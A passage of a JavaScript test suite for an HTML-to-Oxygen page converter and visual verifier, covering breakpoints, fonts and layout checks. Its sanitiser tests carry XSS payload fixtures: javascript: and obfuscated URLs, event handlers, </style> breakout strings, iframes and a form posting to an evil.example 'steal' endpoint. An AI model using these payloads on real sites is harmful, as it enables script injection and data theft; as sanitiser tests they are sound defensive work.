      const outDir = path.join(tmp, 'q9b-out');
      const cli = spawnSync(
        process.execPath,
        [path.join(SCRIPTS_DIR, 'convert.cjs'), fPres, '--prefix', 'q9b-', '--mode', 'preserve', '--offline', '--out', outDir],
        { encoding: 'utf8' }
      );
      assert.strictEqual(cli.status, 0, `convert CLI failed: ${cli.stderr}`);
      const rep = JSON.parse(fs.readFileSync(path.join(outDir, 'report.json'), 'utf8'));
      const r860 = rep.breakpoint_remaps.find((r) => r.original_query.includes('860px'));
      const r540 = rep.breakpoint_remaps.find((r) => r.original_query.includes('540px'));
      const r767 = rep.breakpoint_remaps.find((r) => r.original_query.includes('767px'));
      assert(r860 && r860.oxygen_media_query === '@media (max-width: 767px)', `expected 860->767 remap: ${JSON.stringify(rep.breakpoint_remaps)}`);
      assert.deepStrictEqual(r860.diff_range_px, [768, 860]);
      assert.strictEqual(r860.probe_width, 814);
      assert(r540 && r540.oxygen_media_query === '@media (max-width: 479px)');
      assert.deepStrictEqual(r540.diff_range_px, [480, 540]);
      assert.strictEqual(r540.probe_width, 510);
      assert.strictEqual(r767, undefined, 'exact Oxygen breakpoint 767px must not be reported as a remap');
      assert(cli.stderr.includes('Warning: remapped @media') && cli.stderr.includes('768-860px'), `expected stderr remap warning:\n${cli.stderr}`);
      // stdout must stay valid JSON
      const stdoutSummary = JSON.parse(cli.stdout);
      assert(Array.isArray(stdoutSummary.breakpoint_remaps) && stdoutSummary.breakpoint_remaps.length === 2);

      // Merged mode: Tailwind sm: (min-width: 640px) remaps, md: (min-width: 768px) matches exactly
      const fMrg = writeHtml(tmp, 'q9b-merged.html', `<!doctype html><html><head><style>
        .grid { display: grid; grid-template-columns: 1fr; }
        @media (min-width: 640px) { .sm\\:cols-2 { grid-template-columns: 1fr 1fr; } }
        @media (min-width: 768px) { .md\\:cols-3 { grid-template-columns: 1fr 1fr 1fr; } }
      </style></head><body><div class="grid sm:cols-2 md:cols-3"><div>A</div><div>B</div></div></body></html>`);
      const resMrg = await convert.convertHtmlToOxygen({ input: fMrg, prefix: 'q9bm-', mode: 'merged', offline: true });
      const r640 = resMrg.report.breakpoint_remaps.find((r) => r.original_query.includes('640px'));
      const r768 = resMrg.report.breakpoint_remaps.find((r) => r.original_query.includes('768px'));
      assert(r640 && r640.diff_range_px[0] === 640 && r640.diff_range_px[1] === 767, `expected 640-767 remap in merged mode: ${JSON.stringify(resMrg.report.breakpoint_remaps)}`);
      assert.strictEqual(r768, undefined, 'exact min-width: 768px matches max-width: 767px boundary without remap');
    });

    await test('Quirk 10 & 11: optical-size rule (static-request pin table, no pin for variable requests) + rem-to-px conversion', async () => {
      // 1. Variable Google Font requesting opsz axis: must NOT force font-optical-sizing: none or pin opsz 16
      const fVar = writeHtml(tmp, 'q10-var.html', `<!doctype html><html><head>
        <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Newsreader:opsz,wght@6..72,400&display=swap">
        <style>
          html { font-size: 18px; }
          body { font-family: "Newsreader", Georgia, serif; }
          .lead { font-size: 2rem; margin-bottom: 1.5rem; }
        </style>
      </head><body><p class="lead">Editorial</p></body></html>`);
      const resVar = await convert.convertHtmlToOxygen({ input: fVar, prefix: 'q10v-', mode: 'preserve', offline: true });
      assert(!resVar.css.includes('font-optical-sizing: none'), `variable-opsz Google Font must NOT force font-optical-sizing: none:\n${resVar.css}`);
      assert(!resVar.css.includes("font-variation-settings: 'opsz' 16"), `must NOT hardcode Newsreader opsz 16:\n${resVar.css}`);
      assert(resVar.css.includes('font-size: 36px') && resVar.css.includes('margin-bottom: 27px'), `rem must convert using 18px root:\n${resVar.css}`);

      // 2. Static Google Font (no opsz axis in URL): emits font-optical-sizing: none plus the table's opsz pin
      const fStatic = writeHtml(tmp, 'q10-static.html', `<!doctype html><html><head>
        <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Newsreader:wght@400;700&display=swap">
        <style>body { font-family: "Newsreader", Georgia, serif; }</style>
      </head><body><p>Static cut</p></body></html>`);
      const resStatic = await convert.convertHtmlToOxygen({ input: fStatic, prefix: 'q10s-', mode: 'preserve', offline: true });
      assert(resStatic.css.includes('font-optical-sizing: none'), `static Google Font should emit font-optical-sizing: none:\n${resStatic.css}`);
      assert(resStatic.css.includes("font-variation-settings: 'opsz' 16"), `static Newsreader request should pin the built-in opsz default:\n${resStatic.css}`);
      // A static Google Font that is not in the built-in table gets no pin.
      const fStaticOther = writeHtml(tmp, 'q10-static-other.html', `<!doctype html><html><head>
        <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter:wght@400;700&display=swap">
        <style>body { font-family: "Inter", sans-serif; }</style>
      </head><body><p>Static cut</p></body></html>`);
      const resStaticOther = await convert.convertHtmlToOxygen({ input: fStaticOther, prefix: 'q10o-', mode: 'preserve', offline: true });
      assert(!resStaticOther.css.includes('font-variation-settings'), `no opsz pin for families outside the table:\n${resStaticOther.css}`);

      // 3. Explicit --opsz opt-in works
      const resPin = await convert.convertHtmlToOxygen({ input: fStatic, prefix: 'q10p-', opsz: { newsreader: 16 }, mode: 'preserve', offline: true });
      assert(resPin.css.includes("font-variation-settings: 'opsz' 16"), `explicit --opsz should pin:\n${resPin.css}`);

      // 4. Non-Google-Font page emits NO font-optical-sizing
      const fSysOnly = writeHtml(tmp, 'q10-sys.html', `<!doctype html><html><head><style>
        body { font-family: system-ui, sans-serif; }
      </style></head><body><p>System only</p></body></html>`);
      const resSysOnly = await convert.convertHtmlToOxygen({ input: fSysOnly, prefix: 'q10n-', mode: 'preserve', offline: true });
      assert(!resSysOnly.css.includes('font-optical-sizing'), `non-Google-Font page must not emit font-optical-sizing:\n${resSysOnly.css}`);
      assert.strictEqual(resSysOnly.report.quirks_applied.font_optical_sizing_added, 0);
    });

    await test('Quirk 12 & 13: data-URI SVG kept, inline SVG sized, empty img warned, scripts/on* stripped, RTL kept, no payload.json', async () => {
      const f = writeHtml(tmp, 'q12-13.html', `<!doctype html><html lang="ar" dir="rtl"><head><style>
        .hero { background: none; }
        .btn { font: inherit; }
      </style></head><body>
        <img class="logo" src="${SVG_LOGO_BLUE}" alt="Logo" width="28" height="28">
        <img class="broken" src="" alt="Missing">
        <svg width="24" height="24" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/></svg>
        <form><input type="text" placeholder="Name"><button class="btn" onclick="alert(1)" style="color:red">Send</button></form>
        <script>window.__ran = 1;</script>
      </body></html>`);
      const outDir = path.join(tmp, 'q12-out');
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q12-', out: outDir, mode: 'preserve', offline: true });
      assert(fs.existsSync(path.join(outDir, 'fragment.html')));
      assert(!fs.existsSync(path.join(outDir, 'payload.json')), 'payload.json must no longer be written');
      assert(fs.existsSync(path.join(outDir, 'report.json')));
      assert(res.html.includes('data-oxy-skill-prefix="q12-"') && res.html.includes('data-oxy-skill-collection="q12"'));
      assert(res.html.includes('data:image/svg+xml,'), 'data:image/svg+xml img src must pass through untouched');
      assert(res.html.includes('dir="rtl"') && res.html.includes('lang="ar"'), 'dir and lang must be preserved on root wrapper');
      assert(!res.html.includes('<script') && !res.html.includes('onclick='), 'scripts and on* handlers must be stripped');
      assert(!res.html.includes('style='), 'inline style attributes must be lifted to classes');
      assert(/q12-icon-24x24\s*\{[^}]*width:\s*24px;\s*height:\s*24px/.test(res.css), `inline svg must receive explicit size class:\n${res.css}`);
      assert(res.css.includes('background-color: transparent') && !res.css.includes('background: none'), 'background: none expanded');
      assert(res.report.limitations.empty_src_imgs.length === 1, 'empty src img must be flagged');
      assert(res.report.limitations.buttons_converted_to_textlink === 1);
      assert(res.report.limitations.forms_plain_inputs_only === 1);
      assert(res.report.limitations.scripts_stripped === 1);
      assert(res.report.limitations.event_handlers_stripped === 1);
    });

    await test('Merged mode: Tailwind-style --tw-* variables + min-width media + escaped :hover mapped cleanly', async () => {
      const f = writeHtml(tmp, 'q14-tw.html', `<!doctype html><html><head><style>
        *, ::before, ::after { --tw-bg-opacity: 1; box-sizing: border-box; }
        .bg-slate-900 { background-color: rgb(15 23 42 / var(--tw-bg-opacity)); }
        .grid { display: grid; }
        .grid-cols-1 { grid-template-columns: repeat(1, minmax(0, 1fr)); }
        @media (min-width: 768px) {
          .md\\:grid-cols-3 { grid-template-columns: repeat(3, minmax(0, 1fr)); }
          .md\\:hover\\:text-red-500:hover { color: #ef4444; }
        }
        ul { list-style: none; margin: 0; padding: 0; }
      </style></head><body class="bg-slate-900">
        <div class="grid grid-cols-1 md:grid-cols-3"><a class="md:hover:text-red-500" href="#a">1</a><div>2</div><div>3</div></div>
        <ul><li>One</li></ul>
      </body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q14-', mode: 'auto', offline: true });
      assert.strictEqual(res.report.mode, 'merged', 'auto mode should pick merged for Tailwind/min-width CSS');
      assert(!res.css.includes('--tw-'), `--tw-* vars must be resolved:\n${res.css}`);
      assert(/repeat\(3,\s*minmax\(0(?:px)?,\s*1fr\)\)/.test(res.css), `desktop base must have 3-col grid:\n${res.css}`);
      assert(/@media \(max-width: 767px\)[\s\S]*repeat\(1,\s*minmax\(0(?:px)?,\s*1fr\)\)/.test(res.css), `mobile <=767 must reset to 1-col grid:\n${res.css}`);
      assert(/:hover\s*\{[^}]*color:\s*rgb\(239, 68, 68\)/.test(res.css), `escaped :hover state must survive:\n${res.css}`);
      assert(/list-style(?:-type)?:\s*none/.test(res.css), `ul must emit explicit list-style none:\n${res.css}`);
    });

    await test('Merged mode: escaped Tailwind arbitrary hex color .text-\\[#731B19\\] does not get ID specificity', async () => {
      const f = writeHtml(tmp, 'q15-spec.html', `<!doctype html><html><head><style>
        .text-\\[\\#731B19\\] { color: #731b19; }
        .text-stone-500 { color: #78716c; }
      </style></head><body><div class="text-[#731B19] text-stone-500">Badge</div></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q15-', mode: 'merged', offline: true });
      assert(res.css.includes('rgb(120, 113, 108)'), `later class .text-stone-500 must win over .text-[#731B19]; got:\n${res.css}`);
    });

    await test('Preserve mode: RTL <ul> preserves logical padding-inline-start UA default', async () => {
      const f = writeHtml(tmp, 'q16-rtl-ul.html', `<!doctype html><html dir="rtl" lang="ar"><head><style>
        .list { margin-top: 16px; }
      </style></head><body><ul class="list"><li>عنصر</li></ul></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q16-', mode: 'preserve', offline: true });
      assert(res.css.includes('padding-inline-start: 40px'), `RTL ul must emit logical padding-inline-start: 40px:\n${res.css}`);
    });

    console.log('\n4. verify.cjs unit & seeded-defect tests (offline local-vs-local)');

    await test('verify.cjs parseOxygenNodeId parses standard, bde, autogenerated, and paired base classes', () => {
      assert.deepStrictEqual(verify.parseOxygenNodeId(['oxy-heading', 'oxy-heading-1310-104', 'sd-title']), {
        base: 'oxy-heading',
        postId: 1310,
        nodeId: 104,
        className: 'oxy-heading-1310-104',
      });
      assert.strictEqual(verify.parseOxygenNodeId('bde-text-42-19').nodeId, 19);
      assert.strictEqual(verify.parseOxygenNodeId('autogenerated-oe-box-10-55').nodeId, 55);
      assert.strictEqual(verify.parseOxygenNodeId(['custom-el', 'custom-el-77-33']).nodeId, 33);
      assert.strictEqual(verify.parseOxygenNodeId(['sd-01-2', 'card-1-2']), null);
    });

    const baseHtml = (overrides = {}) => `<!doctype html><html><head><meta charset="utf-8"><style>
      * { box-sizing: border-box; margin: 0; padding: 0; }
      body { font-family: Arial, sans-serif; color: #0f172a; background: #ffffff; padding: 24px; }
      header { display: flex; align-items: center; justify-content: space-between; margin-bottom: 32px; }
      .nav { display: flex; gap: 16px; }
      .nav a { color: #1e293b; text-decoration: none; font-size: 16px; }
      h1 { font-size: 32px; color: ${overrides.h1Color || '#0f172a'}; margin-bottom: 12px; }
      .price { font-size: 24px; font-weight: 700; color: #2563eb; margin-bottom: 12px; }
      .box { width: ${overrides.boxWidth || '100%'}; height: 40px; background: #e2e8f0; }
      ${overrides.extraCss || ''}
    </style></head><body><main id="oxy-main"><div class="oxy-container oxy-container-500-100">
      <header>
        <div class="oxy-image oxy-image-500-108"><img id="brand-logo" src="${overrides.logoSrc || SVG_LOGO_BLUE}" alt="Acme" width="28" height="28"></div>
        <nav class="nav">
          <a class="oxy-text-link oxy-text-link-500-109" href="${overrides.pricingHref !== undefined ? overrides.pricingHref : '/pricing'}">Pricing</a>
          <a class="oxy-text-link oxy-text-link-500-110" href="#features">Features</a>
        </nav>
      </header>
      <section id="features">
        <h1 class="oxy-heading oxy-heading-500-104">${overrides.h1Text || 'Build Faster'}</h1>
        <p class="price oxy-text oxy-text-500-105">${overrides.priceText || '$49/mo'}</p>
        <div class="box oxy-container oxy-container-500-112">Card content</div>
      </section>
    </div></main></body></html>`;

    const refFile = writeHtml(tmp, 'v-ref.html', baseHtml());

    await test('verify.cjs identical local vs local -> pass and compact JSON <= 2048 bytes', async () => {
      const rep = await verify.verifyPages({
        reference: refFile,
        live: refFile,
        widths: [1440, 390],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rep.verdict, 'pass', `expected pass, got findings: ${JSON.stringify(rep.findings)}`);
      assert.strictEqual(rep.summary.findings_count, 0);
      const compact = verify.buildCompactVerdict(rep);
      const bytes = Buffer.byteLength(JSON.stringify(compact), 'utf8');
      assert(bytes <= verify.COMPACT_BYTE_LIMIT, `compact JSON must be <= 2048B, got ${bytes}B`);
    });

    await test('verify.cjs catches swapped tiny 28x28 logo with node_id', async () => {
      const liveSwap = writeHtml(tmp, 'v-swap-logo.html', baseHtml({ logoSrc: SVG_LOGO_RED }));
      const rep = await verify.verifyPages({
        reference: refFile,
        live: liveSwap,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rep.verdict, 'fail');
      const f = rep.findings.find((x) => x.kind === 'image_pixel_mismatch');
      assert(f, `expected image_pixel_mismatch in ${JSON.stringify(rep.findings)}`);
      assert.strictEqual(f.oxygen_node_id, 108);
    });

    await test('verify.cjs catches Oxygen grey 540x540 placeholder SVG', async () => {
      const livePh = writeHtml(tmp, 'v-placeholder.html', baseHtml({ logoSrc: SVG_OXYGEN_PLACEHOLDER }));
      const rep = await verify.verifyPages({
        reference: refFile,
        live: livePh,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rep.verdict, 'fail');
      const f = rep.findings.find((x) => x.kind === 'oxygen_placeholder');
      assert(f, `expected oxygen_placeholder in ${JSON.stringify(rep.findings)}`);
      assert.strictEqual(f.oxygen_node_id, 108);
    });

    await test('verify.cjs catches changed text ($49/mo -> $99/mo) with node_id', async () => {
      const liveText = writeHtml(tmp, 'v-text.html', baseHtml({ priceText: '$99/mo' }));
      const rep = await verify.verifyPages({
        reference: refFile,
        live: liveText,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rep.verdict, 'fail');
      const f = rep.findings.find((x) => x.kind === 'text_mismatch');
      assert(f, `expected text_mismatch in ${JSON.stringify(rep.findings)}`);
      assert.strictEqual(f.ref, '$49/mo');
      assert.strictEqual(f.live, '$99/mo');
      assert.strictEqual(f.oxygen_node_id, 105);
    });

    await test('verify.cjs catches broken href (/pricing -> /wrong) with node_id', async () => {
      const liveHref = writeHtml(tmp, 'v-href.html', baseHtml({ pricingHref: '/wrong' }));
      const rep = await verify.verifyPages({
        reference: refFile,
        live: liveHref,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rep.verdict, 'fail');
      const f = rep.findings.find((x) => x.kind === 'href_mismatch');
      assert(f, `expected href_mismatch in ${JSON.stringify(rep.findings)}`);
      assert.strictEqual(f.ref, '/pricing');
      assert.strictEqual(f.live, '/wrong');
      assert.strictEqual(f.oxygen_node_id, 109);
    });

    await test('verify.cjs catches horizontal overflow on mobile with node_id', async () => {
      const liveOv = writeHtml(tmp, 'v-overflow.html', baseHtml({ boxWidth: '640px' }));
      const rep = await verify.verifyPages({
        reference: refFile,
        live: liveOv,
        widths: [390],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rep.verdict, 'fail');
      const f = rep.findings.find((x) => x.kind === 'horizontal_overflow');
      assert(f, `expected horizontal_overflow in ${JSON.stringify(rep.findings)}`);
      assert.strictEqual(f.oxygen_node_id, 112);
    });

    await test('verify.cjs catches colour change with node_id', async () => {
      const liveCol = writeHtml(tmp, 'v-color.html', baseHtml({ h1Color: '#dc2626' }));
      const rep = await verify.verifyPages({
        reference: refFile,
        live: liveCol,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rep.verdict, 'fail');
      const f = rep.findings.find((x) => x.kind === 'style_mismatch' && x.property === 'color');
      assert(f, `expected color style_mismatch in ${JSON.stringify(rep.findings)}`);
      assert.strictEqual(f.oxygen_node_id, 104);
    });

    await test('verify.cjs effective font comparison: passes equivalent system stacks, fails genuinely different rendered fonts', async () => {
      const refSys = writeHtml(tmp, 'v-font-sys-ref.html', baseHtml({
        extraCss: 'body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }',
      }));
      const liveGeneric = writeHtml(tmp, 'v-font-sys-live-ok.html', baseHtml({
        extraCss: 'body { font-family: sans-serif; }',
      }));
      const repOk = await verify.verifyPages({
        reference: refSys,
        live: liveGeneric,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(repOk.verdict, 'pass', `equivalent system stack vs sans-serif must pass; got: ${JSON.stringify(repOk.findings)}`);
      assert.strictEqual(repOk.findings.filter((x) => x.property === 'font-family').length, 0);

      // Genuinely different rendered font (serif or monospace or bare Apple Color Emoji fallback) must fail
      const liveDiff = writeHtml(tmp, 'v-font-sys-live-bad.html', baseHtml({
        extraCss: 'body { font-family: monospace; }',
      }));
      const repBad = await verify.verifyPages({
        reference: refSys,
        live: liveDiff,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(repBad.verdict, 'fail');
      const ffFinding = repBad.findings.find((x) => x.kind === 'style_mismatch' && x.property === 'font-family');
      assert(ffFinding, `expected font-family style_mismatch when rendered font differs; got: ${JSON.stringify(repBad.findings)}`);
      assert.strictEqual(ffFinding.ref, 'sans-serif');
      assert.strictEqual(ffFinding.live, 'monospace');

      // Tailwind emoji stack: system-ui passes, bare "Apple Color Emoji" fails
      const refTw = writeHtml(tmp, 'v-font-tw-ref.html', baseHtml({
        extraCss: 'body { font-family: ui-sans-serif, system-ui, sans-serif, "Apple Color Emoji", "Segoe UI Emoji"; }',
      }));
      const liveTwOk = writeHtml(tmp, 'v-font-tw-ok.html', baseHtml({
        extraCss: 'body { font-family: system-ui; }',
      }));
      const liveTwBad = writeHtml(tmp, 'v-font-tw-bad.html', baseHtml({
        extraCss: 'body { font-family: "Apple Color Emoji"; }',
      }));
      const repTwOk = await verify.verifyPages({
        reference: refTw,
        live: liveTwOk,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(repTwOk.verdict, 'pass', `Tailwind default vs system-ui must pass: ${JSON.stringify(repTwOk.findings)}`);
      const repTwBad = await verify.verifyPages({
        reference: refTw,
        live: liveTwBad,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(repTwBad.verdict, 'fail');
      assert(repTwBad.findings.some((x) => x.kind === 'style_mismatch' && x.property === 'font-family'), 'bare Apple Color Emoji must fail font-family check');
    });

    await test('verify.cjs --report auto-probes breakpoint_remaps as breakpoint_shift; --extra-widths verifies strictly', async () => {
      const refBp = writeHtml(tmp, 'v-bp-ref.html', baseHtml({
        extraCss: '@media (max-width: 860px) { .box { height: 220px; background: #ef4444; } }',
      }));
      const liveBp = writeHtml(tmp, 'v-bp-live.html', baseHtml({
        extraCss: '@media (max-width: 767px) { .box { height: 220px; background: #ef4444; } }',
      }));
      const reportFile = path.join(tmp, 'v-bp-report.json');
      fs.writeFileSync(
        reportFile,
        JSON.stringify({
          breakpoint_remaps: [
            {
              original_query: '(max-width: 860px)',
              oxygen_breakpoint: 'breakpoint_phone_landscape',
              oxygen_media_query: '@media (max-width: 767px)',
              diff_range_px: [768, 860],
              probe_width: 814,
            },
          ],
        }),
        'utf8'
      );

      // With --report: standard widths pass, 814px probed and surfaced as warn breakpoint_shift finding
      const repShift = await verify.verifyPages({
        reference: refBp,
        live: liveBp,
        widths: [1440, 900, 600, 390],
        extraWidths: [],
        reportPath: reportFile,
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(repShift.verdict, 'pass', `expected pass with breakpoint_shift warning; got: ${JSON.stringify(repShift.findings)}`);
      assert.strictEqual(repShift.summary.warnings, 1);
      assert(repShift.widths['814'] && repShift.widths['814'].breakpoint_shift === true);
      const sf = repShift.findings.find((f) => f.kind === 'breakpoint_shift' && f.severity === 'warn');
      assert(sf && sf.widths.includes(814), `expected warn breakpoint_shift finding at 814px: ${JSON.stringify(repShift.findings)}`);
      const compact = verify.buildCompactVerdict(repShift);
      assert(Buffer.byteLength(JSON.stringify(compact), 'utf8') <= verify.COMPACT_BYTE_LIMIT);
      assert(compact.findings.some((f) => f.kind === 'breakpoint_shift' && f.sev === 'warn'));
      assert(compact.probed_breakpoints && compact.probed_breakpoints.shifted >= 1);

      // With --extra-widths 814 (explicit verified width, no --report): fails strictly
      const repStrict = await verify.verifyPages({
        reference: refBp,
        live: liveBp,
        widths: [1440, 900],
        extraWidths: [814],
        reportPath: null,
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(repStrict.verdict, 'fail');
      assert.strictEqual(repStrict.widths['814'].pass, false);
    });

    await test('verify.cjs returns inconclusive on missing target file', async () => {
      const rep = await verify.verifyPages({
        reference: refFile,
        live: path.join(tmp, 'does-not-exist.html'),
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rep.verdict, 'inconclusive');
    });

    console.log('\n5. Hostile active content, local assets, redirects, and <li> font inheritance');

    await test('convert.cjs strips/neutralises all hostile active content and reports external form actions honestly', async () => {
      const hostileHtml = writeHtml(tmp, 'hostile-all.html', `<!doctype html><html><head>
        <base href="https://evil.example/">
        <meta http-equiv="refresh" content="60;url=https://evil.example/later">
        <style>
          .hero { background-image: url("javascript:alert(1)"); color: #111; }
          .vb { background-image: url("vbscript:msgbox(1)"); color: #222; }
          .datahtml { background-image: url("data:text/html,<script>alert(1)</script>"); color: #333; }
          .datasvg { background-image: url("${SVG_LOGO_BLUE}"); }
        </style>
        <script>alert('head');</script>
      </head><body onload="alert(0)">
        <div class="hero" onclick="alert(1)" onmouseover="alert(2)">Hero</div>
        <a href="javascript:alert(1)">J1</a>
        <a href="JaVaScRiPt:alert(2)">J2</a>
        <a href="  java\tscript:alert(3)">J3</a>
        <a href="vbscript:msgbox(4)">V1</a>
        <a href="data:text/html,<script>alert(5)</script>">D1</a>
        <a href="data:image/svg+xml,<svg onload=alert(6)>">D2</a>
        <a ping="javascript:alert(7) https://ok.example/p" href="/safe">Ping</a>
        <img src="javascript:alert(8)" alt="jsimg">
        <img src="${SVG_LOGO_BLUE}" alt="safe-svg" srcset="javascript:alert(9) 1x, ${SVG_LOGO_BLUE} 2x" onerror="alert(10)">
        <video poster="vbscript:alert(11)"></video>
        <table background="javascript:alert(12)"><tr><td>Cell</td></tr></table>
        <iframe src="https://evil.example/frame"></iframe>
        <object data="https://evil.example/a.swf"></object>
        <embed src="https://evil.example/b.swf">
        <svg width="20" height="20">
          <script>alert('svg')</script>
          <a href="javascript:alert(13)" xlink:href="javascript:alert(14)"><circle r="5" onload="alert(15)"/></a>
          <foreignObject><div onclick="alert(16)">fo</div></foreignObject>
        </svg>
        <form action="https://evil.example/steal" method="post">
          <input type="text" name="q">
          <button formaction="javascript:alert(17)">Go</button>
        </form>
        <template><script>alert(18)</script><iframe src="https://evil.example/t"></iframe></template>
        <math><mtext><script>alert(19)</script></mtext></math>
        <p>&lt;script&gt;escaped&lt;/script&gt;</p>
      </body></html>`);

      for (const mode of ['preserve', 'merged']) {
        const res = await convert.convertHtmlToOxygen({ input: hostileHtml, prefix: `h-${mode[0]}-`, mode, offline: true });
        const frag = res.fragment;
        assert(!/javascript:/i.test(frag), `${mode}: javascript: URL survived:\n${frag}`);
        assert(!/vbscript:/i.test(frag), `${mode}: vbscript: URL survived:\n${frag}`);
        assert(!/data:text\/html/i.test(frag), `${mode}: data:text/html survived:\n${frag}`);
        assert(!/<script\b/i.test(frag), `${mode}: <script> survived:\n${frag}`);
        assert(!/<iframe\b|<object\b|<embed\b|<base\b|<template\b/i.test(frag), `${mode}: active element survived:\n${frag}`);
        assert(!/\son(?:click|mouseover|error|load)\s*=/i.test(frag), `${mode}: on* handler survived:\n${frag}`);
        assert(frag.includes('data:image/svg+xml,'), `${mode}: safe data:image/svg+xml on <img> must be preserved`);
        assert(frag.includes('&lt;script&gt;escaped&lt;/script&gt;'), `${mode}: escaped script text must stay text`);

        const kinds = new Set((res.report.removed_active_content || []).map((x) => x.kind));
        for (const expected of ['base', 'meta_http_equiv', 'script', 'event_handler', 'dangerous_url_attr', 'iframe', 'object', 'embed', 'template', 'dangerous_css_url', 'external_form_action']) {
          assert(kinds.has(expected), `${mode}: missing removed_active_content kind "${expected}"; got: ${[...kinds].join(', ')}`);
        }
        const extForm = res.report.removed_active_content.find((x) => x.kind === 'external_form_action');
        assert.strictEqual(extForm.action, 'flagged', 'external form action must be flagged honestly, not claimed stripped');
        assert(res.report.non_native_notes.some((n) => n.includes('https://evil.example/steal') && n.includes('not stripped')));
      }
    });

    await test('C1 regression: CSS </style> breakout impossible in preserve, merged, keyframes, and patch CSS + final guard', async () => {
      const breakoutHtml = writeHtml(tmp, 'c1-breakout.html', `<!doctype html><html><head><style>
        .card::after { content: "\\3c/style\\3e\\3cscript\\3e alert(1)\\3c/script\\3e"; }
        .x { font-family: "\\3c/style\\3e\\3cimg src=x onerror=alert(2)\\3e", serif; }
        @keyframes kfBreak { from { content: "\\3c/style\\3e\\3cscript\\3e alert(3)\\3c/script\\3e"; } to { opacity: 1; } }
        [data-x="\\3c/style\\3e\\3cscript\\3e alert(30)\\3c/script\\3e"] { color: red; }
      </style></head><body>
        <div class="card">Card</div>
        <p class="x">Font</p>
        <div data-x="</style><script>alert(30)</script>">Attr</div>
      </body></html>`);

      const pw = shared.loadPlaywright();
      const execPath = shared.resolveChromiumPath(pw);
      const browser = await pw.chromium.launch({ ...(execPath ? { executablePath: execPath } : {}), headless: true, args: ['--no-sandbox'] });
      try {
        const page = await browser.newPage();
        for (const mode of ['preserve', 'merged']) {
          const res = await convert.convertHtmlToOxygen({ input: breakoutHtml, prefix: `c1${mode[0]}-`, mode, offline: true });
          assert(!res.css.includes('<'), `${mode}: emitted CSS must never contain raw "<":\n${res.css}`);
          assert(!/<script/i.test(res.fragment), `${mode}: fragment must never contain raw <script:\n${res.fragment}`);
          assert(res.css.includes('\\3c /style>'), `${mode}: expected escaped \\3c in CSS:\n${res.css}`);

          // Patch CSS containing </style><script> and @import must also be neutralized
          const patched = build.applyCssPatch(
            res.fragment,
            '@import url("https://evil.example/p.css");\n.p::after { content: "</style><script>alert(9)</script>"; }'
          );
          assert(!/<script/i.test(patched), `${mode}: patched fragment must never contain <script:\n${patched}`);
          assert(!/@import/i.test(patched), `${mode}: patched fragment must strip @import:\n${patched}`);

          // Parse in real Chromium DOMParser: 0 <script> or broken-out elements
          const activeNodes = await page.evaluate((h) => {
            const d = new DOMParser().parseFromString(`<body>${h}`, 'text/html');
            return [...d.querySelectorAll('script, img[onerror]')].map((el) => el.outerHTML);
          }, patched);
          assert.deepStrictEqual(activeNodes, [], `${mode}: Chromium DOMParser found active nodes: ${JSON.stringify(activeNodes)}`);
        }
      } finally {
        await browser.close();
      }

      // Final assertion guard rejects any fragment with </style breakout or raw <script
      assert.throws(
        () => shared.assertSafeFragment('<style>.a{content:"</style><script>alert(1)</script>"}</style><div>x</div>'),
        /Refused unsafe fragment/
      );
      assert.throws(
        () => shared.assertSafeFragment('<style>.a{content:"<"}</style><div>x</div>'),
        /Refused unsafe fragment/
      );
      assert.throws(
        () => shared.assertSafeFragment('<style>.a{color:red}</style><div><script>alert(1)</script></div>'),
        /Refused unsafe fragment/
      );
    });

    await test('H1 regression: SVG SMIL animation bypass, entity/control-char URL obfuscation, body <link>, and @import removed & reported', async () => {
      // Unit checks for entity decoding & control-char stripping in checkUrlSafety
      assert.strictEqual(shared.checkUrlSafety('&#106;&#97;vascript:alert(1)', 'link').dangerous, true);
      assert.strictEqual(shared.checkUrlSafety('&#x6A;ava&#x09;script&colon;alert(2)', 'link').dangerous, true);
      assert.strictEqual(shared.checkUrlSafety('  \x01java\t\nscript:alert(3)', 'link').dangerous, true);
      assert.strictEqual(shared.checkUrlSafety('vb&#115;cript:msgbox(1)', 'link').dangerous, true);
